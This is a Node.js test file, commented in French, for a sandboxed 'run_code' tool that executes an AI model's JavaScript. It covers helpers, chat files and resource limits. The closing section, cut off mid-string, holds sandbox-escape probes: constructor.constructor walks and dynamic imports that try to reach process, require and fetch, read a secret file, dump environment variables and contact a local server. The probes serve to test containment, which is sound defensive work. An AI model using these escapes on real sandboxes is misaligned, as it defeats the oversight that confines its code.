'use strict'

// run_code : JavaScript du modèle exécuté dans un bac à sable (utils/tools/code.js,
// utils/tools/sandbox). Ce que le modèle reçoit, les aides, les fichiers de la discussion, les
// limites, puis les évasions connues de vm : chacune essaie vraiment de joindre un serveur HTTP
// local et de lire le disque, avec un témoin qui prouve que l'essai réussirait sans les barrières.

const { test, describe, before, after } = require('node:test')
const assert = require('node:assert/strict')
const fs = require('node:fs')
const os = require('node:os')
const path = require('node:path')
const http = require('node:http')
const net = require('node:net')
const dgram = require('node:dgram')
const { spawn } = require('node:child_process')

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'hector-chat-code-test-'))
process.env.HECTOR_DATA_DIR = dir
process.env.HECTOR_TEST_SECRET = 'variable-secrete'
const { getDb } = require('../utils/database')
const settingsModel = require('../models/setting')
const uploads = require('../utils/chatUploads')
const { registry, getTools, definition, validateArguments, validateSettings } = require('../utils/tools')
const { runChat } = require('../utils/tools/run')
const { workspace, safePath, saveArtifact } = require('../utils/tools/storage')
const { collectUrls } = require('../utils/tools/web')
const sandbox = require('../utils/tools/sandbox')
const { prepare, looksLikePython, pythonHelp } = require('../utils/tools/sandbox/source')
const { lockdown } = require('../utils/tools/sandbox/child')
const docs = require('./fixtures/documents')

after(() => {
  getDb().close()
  assert.equal(path.dirname(path.resolve(dir)), path.resolve(os.tmpdir()))
  fs.rmSync(dir, { recursive: true, force: true })
})

const tool = registry.find((t) => t.name === 'run_code')
const cfg = (tools = {}) => ({ ...settingsModel.defaults(), tools: { ...settingsModel.defaults().tools, enabled: true, ...tools } })
/** Appel de l'outil comme dans run.js ; le résultat est lu comme le modèle le reçoit (JSON). */
async function run(code, ctx = {}) {
  const args = validateArguments(tool, typeof code === 'string' ? { code } : code)
  const out = await tool.execute(args, { settings: cfg(), conversationId: 'code', state: {}, ...ctx })
  return JSON.parse(JSON.stringify(out))
}
const value = async (code, ctx) => (await run(code, ctx)).result
const fails = async (code, ctx) => { try { await run(code, ctx) } catch (e) { return e.message } return assert.fail(`aucune erreur : ${code}`) }
async function attach(conversationId, name, content) {
  const info = await uploads.stage(Buffer.isBuffer(content) ? content : Buffer.from(content), name)
  return uploads.claim(info.id, conversationId)
}

// --- Outil et réglage ----------------------------------------------------------------------------

test('registre : chargé d’office, réglage codeExecution actif par défaut, sans demande d’accord', () => {
  assert.equal(tool.core, true)
  assert.equal(tool.approval, undefined)
  assert.equal(tool.policy, undefined)
  assert.equal(settingsModel.loadSettings().tools.codeExecution, true)
  const has = (s, o) => getTools(s, o).some((t) => t.name === 'run_code')
  assert.equal(has(cfg()), true)
  assert.equal(has(cfg(), { readOnly: true }), true, 'une réponse régénérée calcule aussi : rien n’est écrasé')
  assert.equal(has(cfg({ codeExecution: false })), false)
  assert.equal(has(cfg({ enabled: false })), false)
  validateSettings({ codeExecution: false })
  assert.throws(() => validateSettings({ codeExecution: 'oui' }), /codeExecution doit être un booléen/)
  for (const profile of [null, 'large']) {
    const f = definition(tool, profile).function
    assert.match(f.description, /JavaScript/)
    assert.match(f.description, /parseCSV\(files\["name\.csv"\]\)/)
    assert.deepEqual(f.parameters.required, ['code'])
  }
})

test('arguments : alias, clôture Markdown, champs en trop, code échappé deux fois', async () => {
  for (const key of ['script', 'js', 'source', 'javascript']) assert.deepEqual(validateArguments(tool, { [key]: '1 + 1', language: 'javascript' }), { code: '1 + 1' })
  assert.throws(() => validateArguments(tool, {}), /put the JavaScript in "code"/)
  assert.equal(await value('```js\nconst a = 20\na * 2\n```'), '40')
  assert.equal(await value('const a = 1;\\nconst b = 2;\\na + b'), '3')
  assert.equal(await value('"a\\nb".length'), '3', 'un « \\n » voulu dans une chaîne reste tel quel')
})

// --- Ce qui revient -------------------------------------------------------------------------------

test('valeur de la dernière expression, sorties, await et return au premier niveau', async () => {
  const cases = [
    ['1 + 1', '2'],
    ['const a = [3, 1, 2]\na.sort()', '[1, 2, 3]'],
    ['const a = [3, 1, 2];\na.sort(); // trié', '[1, 2, 3]'],
    ['await Promise.resolve(5)', '5'],
    ['async function main() { return 7 }\nmain()', '7'],
    ['return { a: 1, b: "x" }', '{ a: 1, b: "x" }'],
    ['const total = 3, mean = 4\n{ total, mean }', '{ total: 3, mean: 4 }'],
    ['{ total: 3, mean: 4 }', '{ total: 3, mean: 4 }'],
    ['let sum = 0\nfor (let i = 0; i < 10; i++) sum += i\nsum', '45'],
    ['const x = [1, 2, 3]\n  .map((n) => n * 2)\nx\n  .join("-")', '2-4-6'],
    ['const s = `a${[1, 2].map((x) => `${x}`)}b`\ns.length', '5'],
    ['const a = 6, b = 2\nconst r = a\n/ b\nr', '3'],
    ['"a/b".split(/[/]/)', '["a", "b"]'],
    ['const o = {\n  a: 1,\n}\no.a // fin\n/* encore */', '1'],
    ['if (true) {\n  1\n}\n"fini"', 'fini'],
    ['new Date(Date.UTC(2026, 1, 28) + 86400000)', '2026-03-01T00:00:00.000Z'],
    ['new Map([["a", 1]])', 'Map { "a" => 1 }'],
    ['0.1 + 0.2', '0.30000000000000004'],
    ['0 / 0', 'NaN'],
  ]
  await Promise.all(cases.map(async ([code, expected]) => assert.equal(await value(code), expected, code)))
  const r = await run('console.log("a", 1, { b: [1, 2] })\nconsole.log(f(2))\nfunction f(x) { return x * 2 }')
  assert.equal(r.output, 'a 1 { b: [1, 2] }\n4')
  assert.equal('result' in r, false, 'une déclaration n’est pas une valeur')
  assert.equal(typeof r.durationMs, 'number')
})

test('une boucle sans accolades en dernière ligne n’est pas coupée au premier tour', async () => {
  assert.equal((await run('for (const x of [1, 2, 3])\n  console.log(x)')).output, '1\n2\n3')
  assert.equal((await run('let i = 0\nwhile (i < 3)\n  console.log(i++)')).output, '0\n1\n2')
  // Un « if » entre la boucle et la dernière ligne.
  assert.equal((await run('for (const x of [1, 2, 3])\n  if (x > 1)\n    console.log(x)')).output, '2\n3')
  assert.equal((await run('for (const x of [1, 2, 3])\n  if (x > 5)\n    console.log("a")\n  else if (x > 1) // suite\n    console.log(x)')).output, '2\n3')
})

test('dates : un jour reste un jour, quelle que soit l’heure de la machine', async () => {
  assert.equal(await value('const d = new Date(2026, 2, 15)\nd.setDate(d.getDate() + 90)\nd.toISOString().slice(0, 10)'), '2026-06-13')
  assert.equal(await value('const d = new Date("2026-03-15")\nd.setDate(d.getDate() + 90)\nd.toISOString().slice(0, 10)'), '2026-06-13')
  assert.equal(await value('(new Date(2026, 5, 1) - new Date(2026, 2, 1)) / 86400000'), '92', 'pas d’heure d’été')
  assert.equal(await value('new Date(2026, 2, 1)'), '2026-03-01T00:00:00.000Z')
})

test('grands entiers : les derniers chiffres arrondis sont signalés, les autres nombres non', async () => {
  for (const code of ['123456789 * 987654321', 'const x = 2 ** 64\nconsole.log(`Résultat : ${x}.`)', '9007199254740993 + 2']) assert.match((await run(code)).next, /last digits .+ rounded, not exact\. .+ BigInt/, code)
  assert.match((await run('2 ** 64', { promptProfile: 'large' })).next, /BigInt/)
  for (const code of ['2n ** 64n', 'String(2n ** 64n)', '9007199254740991', '10 ** 18', '2 ** 90', '"FR7630006000011234567890189"', '1 / 3', '"73282932000074"']) assert.equal('next' in await run(code), false, code)
})

test('rien d’imprimé : le résultat dit quoi faire ; sortie trop longue : coupée et signalée', async () => {
  assert.match((await run('const x = 1')).next, /gave nothing back/)
  const long = await run('for (let i = 0; i < 5000; i++) console.log("ligne " + i)')
  assert.equal(long.truncated, true)
  assert.ok(long.output.length <= sandbox.MAX_OUTPUT_CHARS)
  assert.match(long.next, /^\d+ more characters were cut from the output\. Print a summary/)
  const large = await run('for (let i = 0; i < 5000; i++) console.log("ligne " + i)', { promptProfile: 'large' })
  assert.match(large.next, /^\d+ more characters were cut from the output\.$/)
  assert.ok((await value('Array.from({ length: 1e5 }, (_, i) => i)')).endsWith('... 99800 more\n]'))
})

test('erreurs : ligne fautive, ce qui était imprimé, suite', async () => {
  const e = await fails('const rows = []\nconsole.log("début")\nconst n = rows[0].name\nn')
  assert.equal(e, 'TypeError: Cannot read properties of undefined (reading \'name\')\nLine 3: const n = rows[0].name\nPrinted before that:\ndébut\nNext: fix the code and call run_code again with the whole corrected code.')
  assert.match(await fails('const a = 1\nconst b = (2\nb'), /^SyntaxError: .+\nLine 3: b\n/)
  assert.match(await fails('throw "non"'), /^Error: non/)
  // Point-virgule manquant avant un tableau : la vraie cause est dite.
  assert.match(await fails('const rows = [1, 2]\n[sum(rows), 2]'), /Next: a line that starts with \[ or \( continues the line before it/)
  // Variable nommée comme l'aide qu'elle appelle.
  assert.match(await fails('const sum = sum([1, 2])\nsum'), /Next: give this variable another name: one called sum hides the sum you use on the same line/)
  assert.match(await fails('require("fs").readFileSync("a.csv")'), /require\("fs"\) is not available: there are no modules here\. Use files\["name\.csv"\]/)
  assert.match(await fails('import fs from "fs"\nfs'), /import is not available: there are no modules here/)
  assert.match(await fails('await import("node:fs")'), /import is not available: there are no modules here/)
  assert.match(await fails('await fetch("https://example.org")'), /fetch is not available: this code has no network access/)
  assert.match(await fails('await new Promise(() => {})'), /waits for a promise that nothing resolves/)
})

test('erreurs pour l’interface : l’échec en morceaux, le code Python reconnu', async () => {
  const seen = []
  await fails('console.log("avant")\nnull.x', { update: (p) => seen.push(p) })
  assert.equal(seen[0].run.output, 'avant\n')
  assert.equal(seen[0].run.line, 2)
  assert.match(seen[0].run.error, /^TypeError: Cannot read/)
  await fails('def f(a):\n    return a', { update: (p) => seen.push(p) })
  assert.equal(seen[1].run.python, true)
})

test('Python : l’erreur le dit et donne l’équivalent JavaScript de ce qui est utilisé', async () => {
  const e = await fails('import pandas as pd\ndf = pd.read_csv("ventes.csv")\nfor x in df["prix"]:\n    print(f"{x} €")')
  assert.match(e, /^This is Python\. run_code runs JavaScript only\./)
  for (const part of ['const rows = parseCSV(files["x.csv"])', 'console.log(x)', 'for (const x of xs) { }', '`${a} ${b}`', 'Next: rewrite the code in JavaScript']) assert.ok(e.includes(part), part)
  assert.doesNotMatch(e, /sorted\(xs\)|function f/)
  assert.match(await fails('xs = [3, 1]\nsorted(xs)[0] + len(xs)'), /This is Python/)
  assert.match(await fails('print([x * 2 for x in [1, 2]])'), /This is Python/)
  for (const js of ['const a = {', 'const total = lignes.length\ntotal', 'for (const x of y { }', 'if (a) { b( }']) assert.equal(looksLikePython(js), false, js)
  assert.match(await fails('const v = [3, 1]\nmax(v)'), /^ReferenceError: max is not defined\nLine 2: max\(v\)/, 'du JavaScript qui oublie Math')
  assert.match(pythonHelp('while True:\n  pass'), /if \(a\)|const x of xs|null, true, false/)
  assert.equal((await run('print(sum([1, 2, 3]))')).output, '6', 'ce qui se comprend des deux côtés marche')
})

// --- Aides ------------------------------------------------------------------------------------------

test('statistiques : colonnes, vides ignorés, jamais de NaN silencieux', async () => {
  const rows = 'const rows = [{ p: 10, n: "a" }, { p: null, n: "b" }, { p: 20.5, n: "c" }];\n'
  assert.equal(await value(`${rows}[sum(rows, "p"), mean(rows, "p"), median(rows, "p"), sum(rows, (r) => r.p * 2)]`), '[30.5, 15.25, 15.25, 61]')
  assert.equal(await value('[sum(Array(10).fill(0.1)), sum(1, 2, 3), sum(["2", "3,5"]), median([3, 1, 2]), round(stdev([2, 4, 4, 4, 5, 5, 7, 9]), 3), sum([])]'), '[1, 6, 5.5, 2, 2.138, 0]')
  assert.equal(await value('[round(1.005, 2), round(2.5), round(-1.005, 2), round(1234.5678, 1), round(1e-9, 2)]'), '[1.01, 3, -1.01, 1234.6, 0]')
  assert.match(await fails('sum(["12", "abc"])'), /sum, item 2: "abc" is not a number/)
  assert.match(await fails('sum(["1,234"])'), /is not a number/, 'virgule des milliers ou décimale : à préciser')
  assert.match(await fails(`${rows}sum(rows, "prix")`), /no column "prix"\. Columns: p, n/)
  assert.match(await fails(`${rows}sum(rows)`), /Name the column: sum\(rows, "p"\)/)
  assert.match(await fails('mean([])'), /the list is empty/)
})

test('parseCSV : séparateurs, guillemets, nombres français et anglais, codes gardés en texte', async () => {
  const show = (text, options = '') => value(`parseCSV(${JSON.stringify(text)}${options})`)
  assert.equal(await show('ville;prix;code\nParis;1 234,50;01000\n"Lyon ; ""2""";7;69001\n'), '[{ ville: "Paris", prix: 1234.5, code: "01000" }, { ville: "Lyon ; \\"2\\"", prix: 7, code: "69001" }]')
  assert.equal(await show('a,b\n"1,234",x\n12.5,"y\nz"\n'), '[{ a: 1234, b: "x" }, { a: 12.5, b: "y\\nz" }]')
  assert.equal(await show('a;b\n1.234;x\n2.500,50;y\n'), '[{ a: 1234, b: "x" }, { a: 2500.5, b: "y" }]', 'point des milliers dans une colonne à virgule décimale')
  assert.equal(await show('a;b\n1.234;x\n2.5;y\n'), '[{ a: 1.234, b: "x" }, { a: 2.5, b: "y" }]')
  assert.equal(await show('\ufeffa\tb\r\n1\t\r\n\r\n2\t3\r\n'), '[{ a: 1, b: null }, { a: 2, b: 3 }]')
  assert.equal(await show('a,a,\n1,2,3'), '[{ a: 1, a_2: 2, column_3: 3 }]')
  assert.equal(await show('1,2\n3,x', ', { header: false }'), '[[1, "2"], [3, "x"]]')
  assert.equal(await show('n\n12\nn/a'), '[{ n: "12" }, { n: "n/a" }]', 'une colonne mêlée reste du texte')
  assert.equal(await value('toCSV([{ a: 1, b: "x,y" }, { a: null, c: "\\"" }])'), 'a,b,c\n1,"x,y",\n,,""""')
  assert.equal(await value('toCSV([["a", "b"], [1, 2]], ";")'), 'a;b\n1;2')
  assert.equal((await run('console.table([{ a: 1, b: "x|y" }, { a: 2 }])')).output, '| a | b |\n| --- | --- |\n| 1 | x\\|y |\n| 2 |  |')
})

test('texte et octets : base64, UTF-8, minuteries sans attente', async () => {
  assert.equal(await value('atob(btoa("Bonjour")) + new TextDecoder().decode(new TextEncoder().encode("é€😀"))'), 'Bonjouré€😀')
  assert.equal(await value('btoa("ab")'), 'YWI=')
  const started = Date.now()
  assert.equal(await value('const t = []\nsetTimeout(() => t.push("b"), 5000)\nsetTimeout(() => t.push("a"), 1000)\nawait new Promise((r) => setTimeout(r, 60000))\nt.join("")'), 'ab')
  assert.ok(Date.now() - started < 5000, 'l’attente est fictive')
})

// --- Fichiers de la discussion ------------------------------------------------------------------------

test('files : pièce jointe par nom, chemin, casse ou rang ; texte et octets', async () => {
  const c = 'fichiers'
  await attach(c, 'Ventes 2026.csv', 'produit;prix\nPomme;1,5\nPoire;2,5\n')
  await attach(c, 'ancien.csv', Buffer.from('nom,prix\nCaf\xe9,3\n', 'latin1'))
  await attach(c, 'image.png', Buffer.from('89504e470d0a1a0a0000000d49484452', 'hex'))
  const on = { conversationId: c }
  for (const key of ['files["Ventes 2026.csv"]', 'files["uploads/Ventes 2026.csv"]', 'files["ventes 2026.csv"]', 'files["Ventes 2026.csv"].text', 'files.find((f) => f.name.startsWith("Ventes"))', 'files.get("Ventes 2026.csv")']) {
    assert.equal(await value(`sum(parseCSV(${key}), "prix")`, on), '4', key)
  }
  assert.equal(await value('Object.keys(files).sort()', on), '["Ventes 2026.csv", "ancien.csv", "image.png"]')
  assert.equal(await value('[files.length, "ancien.csv" in files, "x" in files]', on), '[3, true, false]')
  assert.equal(await value('files["ancien.csv"].split("\\n")[1]', on), 'Café,3', 'Windows-1252 décodé')
  assert.equal(await value('files["ancien.csv"].bytes[12]', on), '233', 'octets d’origine')
  assert.equal(await value('files["image.png"].bytes.slice(1, 4)', on), 'Uint8Array(3) [80, 78, 71]')
  assert.match(await fails('files["image.png"].text', on), /has no text \(binary file\): use \.bytes/)
  assert.match(await fails('files["vente.csv"].text', on), /There is no file "vente\.csv"\. Files of this conversation: "/)
  assert.match(await fails('files["a.csv"]', { conversationId: 'vide' }), /This conversation has no file: the user has to attach one/)
})

test('files : classeur et document par leur texte extrait, fichiers créés, réglage Fichiers coupé', async () => {
  const c = 'documents'
  await attach(c, 'ventes.xlsx', docs.makeXlsx())
  await attach(c, 'rapport.docx', docs.makeDocx())
  saveArtifact(c, 'outputs/note.json', '{"n": 3}')
  const on = { conversationId: c }
  assert.equal(await value('parseCSV(files["ventes.xlsx"])[0]["Quantité"]', on), '12.5')
  assert.equal(await value('Object.keys(parseCSV(files["ventes.xlsx"], { sheet: "Cachée" })).length', on), '0')
  assert.match(await fails('parseCSV(files["ventes.xlsx"], { sheet: "Nord" })', on), /no sheet "Nord"\. Sheets: Ventes, Cachée/)
  assert.equal(await value('files["rapport.docx"].includes("Rapport annuel")', on), 'true')
  assert.equal(await value('JSON.parse(files["note.json"]).n', on), '3', 'nom seul d’un fichier créé')
  const off = { ...on, settings: cfg({ files: false }) }
  assert.equal(await value('Object.keys(files).sort()', off), '["rapport.docx", "ventes.xlsx"]', 'seulement les pièces jointes')
  assert.match(await fails('save("a.txt", "x")', off), /the user turned chat files off/)
})

test('files : un fichier trop gros reste nommé, seule sa lecture échoue', async () => {
  const c = 'gros'
  fs.mkdirSync(path.join(workspace(c), 'uploads'))
  fs.writeFileSync(safePath(workspace(c), 'uploads/gros.csv'), Buffer.alloc(26 * 1024 * 1024, 'a'))
  fs.writeFileSync(safePath(workspace(c), 'uploads/petit.csv'), 'a\n1\n')
  assert.equal(await value('files.map((f) => f.name)', { conversationId: c }), '["gros.csv", "petit.csv"]')
  assert.match(await fails('files["gros.csv"].text', { conversationId: c }), /"gros\.csv" is too large for run_code \(26\.0 MB, 25 MB in all\)/)
})

test('save : fichiers téléchargeables dans outputs/, sans écraser, rien après un échec', async () => {
  const on = { conversationId: 'sorties' }
  const read = (p) => fs.readFileSync(safePath(workspace('sorties'), p), 'utf8')
  const r = await run('save("résultat.csv", [{ a: 1, b: "é" }])\nsave("../../x/données.json", { n: 1 })\nsave("o.bin", new Uint8Array([1, 2, 255]))', on)
  assert.deepEqual(r.files.map((f) => f.path), ['outputs/résultat.csv', 'outputs/données.json', 'outputs/o.bin'])
  assert.match(r.files[0].url, /^\/api\/artifacts\/sorties\?path=outputs%2F/)
  assert.match(r.next, /already sees these files as a download card/)
  assert.equal(read('outputs/résultat.csv'), 'a,b\n1,é')
  assert.deepEqual([...fs.readFileSync(safePath(workspace('sorties'), 'outputs/o.bin'))], [1, 2, 255])
  const again = await run('save("résultat.csv", "v1"); save("résultat.csv", "v2")', on)
  assert.deepEqual(again.files.map((f) => f.path), ['outputs/résultat (2).csv'])
  assert.equal(read('outputs/résultat (2).csv'), 'v2')
  assert.equal(read('outputs/résultat.csv'), 'a,b\n1,é')
  await fails('save("jamais.txt", "x")\nnull.x', on)
  assert.equal(fs.existsSync(path.join(workspace('sorties'), 'outputs', 'jamais.txt')), false)
  assert.match(await fails('for (let i = 0; i < 30; i++) save(`f${i}.txt`, "x")', on), /20 files at most/)
  // La taille se compte en octets : 19 millions de « é » en font 38 Mo, refusés et non perdus.
  assert.match(await fails('save("accents.txt", "é".repeat(19e6))', on), /too much data \(20 MB at most\)/)
  const big = await run('for (let i = 0; i < 25; i++) save("etape.txt", "x".repeat(1e6))\nsave("vide.txt", "")\nsave("é.txt", "é€😀\\n")', on)
  assert.deepEqual(big.files.map((f) => [f.path, f.size]), [['outputs/etape.txt', 1e6], ['outputs/vide.txt', 0], ['outputs/é.txt', 10]])
  assert.equal(read('outputs/é.txt'), 'é€😀\n')
})

// --- Limites --------------------------------------------------------------------------------------------

describe('limites', () => {
  const raw = (code, options) => sandbox.runCode({ source: prepare(code).source, ...options })

  test('durée : boucle synchrone ou d’await arrêtée, ce qui était imprimé est gardé', async () => {
    for (const loop of ['while (true) {}', 'while (true) await 0', 'setInterval(() => { for (;;) {} }, 1)']) {
      const r = await raw(`console.log("vu")\n${loop}`, { timeoutMs: 400 })
      assert.equal(r.stopped, 'timeout', loop)
      assert.equal(r.output, 'vu\n', loop)
    }
    // Une valeur dont l'affichage ne finit pas : le délai s'applique aussi au bilan.
    assert.equal((await raw('({ get a() { for (;;) {} } })', { timeoutMs: 400 })).stopped, 'timeout')
  })

  test('mémoire, sortie, profondeur d’appel', async () => {
    assert.equal((await raw('const a = []\nwhile (true) a.push(new Array(1e5).fill(1.5))')).stopped, 'memory')
    assert.match((await raw('const f = () => f()\nf()')).error.message, /Maximum call stack/)
    const saved = await raw('save("a.txt", "x".repeat(21 * 1024 * 1024))')
    assert.match(saved.error.message, /too much data \(20 MB at most\)/)
  })

  test('bilan forgé par le code : jamais analysé au-delà de sa taille normale', async () => {
    // Le code détourne ce qui sert à écrire le bilan : 2,6 Mo ou 60 Mo d'objets vides.
    for (const count of [9e5, 2e7]) {
      const r = await raw(`const many = new Array(${count}).fill({})\nArray.prototype.map = () => [many]\n1`)
      assert.ok(['crash', 'output'].includes(r.stopped), JSON.stringify(r).slice(0, 200))
      assert.deepEqual(r.files, [])
    }
    const long = await raw('throw new Error("x".repeat(5e6))')
    assert.equal(long.error.message.length, 2000, 'un long message d’erreur est coupé, pas perdu')
  })

  test('priorité normale : un processeur occupé ne transforme pas un calcul en dépassement de délai', async (t) => {
    // Mesuré sur 16 cœurs saturés : 33 s puis arrêt en priorité basse, 1,7 s en priorité normale.
    const lowered = t.mock.method(os, 'setPriority', () => {})
    assert.equal((await raw('1 + 1')).value, '2')
    assert.equal(lowered.mock.callCount(), 0)
  })

  test('Intl : copies de texte et calendriers lourds comptés', async () => {
    // Bornés à 300 Mo si le compte manquait.
    const spent = 'const spent = new Uint8Array(9.8e8), a = [], text = "x".repeat(5e6), s = new Intl.Segmenter("fr")\n'
    assert.match((await raw(`${spent}for (let i = 0; i < 30; i++) a.push(s.segment(text))`)).error?.message || '', /^Too much memory: .+ Intl\.Segmenter/)
    assert.match((await raw(`${spent}const one = s.segment(text)\nfor (let i = 0; i < 30; i++) a.push(one[Symbol.iterator]())`)).error?.message || '', /^Too much memory: .+ Intl\.Segmenter/)
    assert.match((await raw(`${spent}for (let i = 0; i < 400; i++) a.push(new Intl.DateTimeFormat("he-u-ca-hebrew"))`)).error?.message || '', /^Too much memory: .+ Intl objects/)
    assert.equal((await raw('[...new Intl.Segmenter("fr", { granularity: "word" }).segment("Bonjour le monde")].filter((s) => s.isWordLike).length')).value, '3')
  })

  test('tableaux typés et objets Intl : hors du tas, bornés à part', async () => {
    // Chaque détour qui réserverait des octets sans passer par le constructeur compté.
    const loops = {
      constructeur: 'a.push(new Uint8Array(1e8).fill(1))',
      'liste factice': 'a.push(new Float64Array({ length: 1e6 }))',
      'longueur qui change': 'let k = 0\na.push(new Float64Array({ get length() { return k++ ? 1 : 1e6 } }))',
      'from et of': 'a.push(Uint8Array.from({ length: 1e6 }), Uint8Array.of(1, 2, 3))',
      'objet constructor': 'a.push(new (new Uint8Array(1).constructor)(1e8))',
      'sous-classe': 'a.push(new (class extends Uint8Array {})(1e8))',
      'Reflect.construct': 'a.push(Reflect.construct(Uint8Array, [1e8], Array))',
      'slice sans constructeur': 'big.constructor = undefined\na.push(big.slice())',
      'map et toSorted': 'a.push(big.map((x) => x), big.toSorted(), big.with(0, 1))',
      'tampon redimensionnable': 'const b = new ArrayBuffer(8, { maxByteLength: 1e8 })\nb.resize(1e8)\na.push(b)',
      'tampon transféré': 'a.push(new ArrayBuffer(8).transfer(1e8))',
      'tampon coupé': 'const b = big.buffer\nb.constructor = undefined\na.push(b.slice(0))',
      'Intl.DateTimeFormat': 'a.push(new Intl.DateTimeFormat("fr"))',
      'Intl sans new': 'a.push(Intl.DateTimeFormat("fr").constructor("fr"))',
    }
    await Promise.all(Object.entries(loops).map(async ([name, loop]) => {
      // Budget presque épuisé d'abord : seul le détour compte.
      const r = await raw(`const spent = new Uint8Array(9.8e8), a = [], big = new Uint8Array(2e7)\nwhile (true) {\n${loop}\n}`)
      assert.ok(/^Too much memory: 1024 MB at most in all for/.test(r.error?.message) || r.stopped === 'memory', `${name} : ${JSON.stringify(r).slice(0, 300)}`)
    }))
    // L'usage ordinaire ne change pas.
    const ok = await raw(`class Pile extends Float32Array {}
      const p = new Pile([3, 1, 2]), u = new Uint8Array([1, 2, 3]), b = new ArrayBuffer(4)
      new DataView(b).setInt16(0, 258)
      const checks = [u instanceof Uint8Array, u.constructor === Uint8Array, p instanceof Pile, p.slice(1) instanceof Pile, new Uint8Array(b)[1] === 2,
        new Uint8Array(b, 1, 2).length === 2, new Uint8Array(new Set([7, 8])).length === 2, new Uint8Array().length === 0, new Float64Array(u)[2] === 3,
        Uint8Array.from([1, 2], (x) => x * 2)[1] === 4, u.map((x) => x + 1).join() === '2,3,4', u.toSorted((x, y) => y - x)[0] === 3, u.buffer instanceof ArrayBuffer,
        b.slice(1).byteLength === 3, Object.prototype.toString.call(u) === '[object Uint8Array]', Uint8Array.BYTES_PER_ELEMENT === 1, Uint8Array.name === 'Uint8Array',
        new Intl.NumberFormat('en').format(1234.5) === '1,234.5', new Intl.NumberFormat('en') instanceof Intl.NumberFormat, (1234.5).toLocaleString('en') === '1,234.5']
      checks.map((c, i) => c ? '' : i).filter((x) => x !== '')`)
    assert.equal(ok.value, '[]', JSON.stringify(ok))
    assert.match((await raw('new Uint8Array(-1)')).error.message, /Invalid typed array length/)
    assert.match((await raw('Uint8Array(3)')).error.message, /requires 'new'/)
  })

  test('interruption : le processus est arrêté tout de suite, la place est rendue', async () => {
    const stop = new AbortController()
    const started = Date.now()
    setTimeout(() => stop.abort(new Error('Stop')), 200)
    await assert.rejects(raw('while (true) {}', { signal: stop.signal }), /Stop/)
    assert.ok(Date.now() - started < 5000)
    // En file derrière deux codes, puis interrompu : n'entre jamais.
    const queued = new AbortController()
    const busy = [raw('while (true) {}', { timeoutMs: 600 }), raw('while (true) {}', { timeoutMs: 600 })]
    const third = raw('1', { signal: queued.signal })
    queued.abort(new Error('Annulé'))
    await assert.rejects(third, /Annulé/)
    await Promise.all(busy)
    assert.equal((await raw('1 + 1')).value, '2')
  })

  test('deux processus au plus à la fois', async () => {
    const times = await Promise.all([1, 2, 3].map(async () => { await raw('const t = Date.now()\nwhile (Date.now() - t < 500) {}'); return Date.now() }))
    times.sort((a, b) => a - b)
    assert.ok(times[2] - times[0] > 400, `le troisième attend son tour (${times[2] - times[0]} ms)`)
  })
})

// --- Évasions ---------------------------------------------------------------------------------------------

describe('évasions : ni réseau, ni disque, ni environnement', () => {
  let server, udp, pipes, port, pipe
  let hits = []
  const secret = path.join(dir, 'secret.txt')

  before(async () => {
    fs.writeFileSync(secret, 'contenu-secret')
    server = http.createServer((req, res) => { hits.push(`http ${req.url}`); res.end('ok') })
    server.on('connection', () => hits.push('tcp'))
    await new Promise((r) => server.listen(0, '127.0.0.1', r))
    port = server.address().port
    udp = dgram.createSocket('udp4').on('message', () => hits.push('udp'))
    await new Promise((r) => udp.bind(0, '127.0.0.1', r))
    pipe = process.platform === 'win32' ? `\\\\.\\pipe\\hector-code-test-${process.pid}` : path.join(dir, 'tube')
    pipes = net.createServer(() => hits.push('tube'))
    await new Promise((r) => pipes.listen(pipe, r))
  })
  after(async () => {
    server.closeAllConnections()
    await new Promise((r) => server.close(r))
    udp.close()
    pipes.close()
  })

  // Tout ce qu'un objet venu de Node permettrait : créer une fonction dans son royaume, y trouver
  // process, require, fetch, puis joindre le serveur et lire le fichier.
  const PROBE = () => `
const found = []
const use = (G, how) => {
  if (!G) return
  for (const name of ['process', 'require', 'fetch', 'WebSocket', 'Buffer', 'module', 'setTimeout']) if (typeof G[name] !== 'undefined' && G !== globalThis) found.push(how + ':' + name)
  try { const p = G.process; if (p && p.env) found.push(how + ':env ' + JSON.stringify(p.env)) } catch {}
  try { G.fetch && G !== globalThis && G.fetch('http://127.0.0.1:${port}/' + how) } catch {}
  for (const get of [() => G.process.getBuiltinModule, () => G.process.mainModule.require, () => G.require, () => G.process.binding]) {
    try { const load = get(); load('http').get('http://127.0.0.1:${port}/' + how); found.push(how + ':module') } catch {}
    try { found.push(how + ':fs ' + get()('fs').readFileSync(${JSON.stringify(secret)}, 'utf8')) } catch {}
  }
}
const seen = new Set()
const attack = (x, how, depth = 0) => {
  if (x === null || (typeof x !== 'object' && typeof x !== 'function') || seen.has(x) || depth > 6 || seen.size > 4000) return
  seen.add(x)
  if (typeof x === 'function') {
    for (const src of ['return this', 'return globalThis', 'return process']) {
      try { const G = x('return 1'); if (G === undefined) break } catch {}
      break
    }
  }
  let c
  try { c = x.constructor } catch {}
  for (const F of [c, c && c.constructor]) {
    if (typeof F !== 'function') continue
    try { const G = F('return typeof globalThis === "object" ? globalThis : this')(); found.push(how + ':codegen'); use(G, how) } catch {}
    try { F('return import("node:http")')().then((m) => m.get('http://127.0.0.1:${port}/import')) } catch {}
  }
  if (typeof x === 'function') { try { attack(x.caller, how + '.caller', depth + 1) } catch {} try { attack(x.arguments, how + '.arguments', depth + 1) } catch {} }
  try { attack(Object.getPrototypeOf(x), how + '.proto', depth + 1) } catch {}
  let names = []
  try { names = Reflect.ownKeys(x) } catch {}
  for (const k of names) { try { attack(x[k], how + '.' + String(k), depth + 1) } catch {} }
}
`
  const ATTACKS = {
    'constructor.constructor de this et des aides': `
attack(this, 'this'); attack(globalThis, 'global'); attack(console.log, 'console.log'); attack(files, 'files'); attack(parseCSV, 'parseCSV')
for (const k of Reflect.ownKeys(globalThis)) { try { attack(globalThis[k], 'global.' + String(k)) } catch {} }
attack(function () { return this }(), 'sloppy'); attack((function () { return arguments })(), 'arguments')`,
    'pont du bac à sable (étape cachée)': `
attack(__run_code_step, 'step'); attack(__run_code_step('collect'), 'collect'); attack(__run_code_step('keep', {}), 'keep')
const old = JSON.stringify; JSON.stringify = function (v) { attack(this, 'json'); attack(arguments, 'jsonargs'); return old(v) }`,
    'erreur et promesse d’un import dynamique': `
const p = import('node:http'); attack(p, 'import')
try { const m = await p; found.push('import:module'); m.get('http://127.0.0.1:${'${port}'}/import') } catch (e) { attack(e, 'importError'); attack(e.constructor, 'importErrorClass'); if (!(e instanceof Error)) console.log('erreur de Node atteinte') }
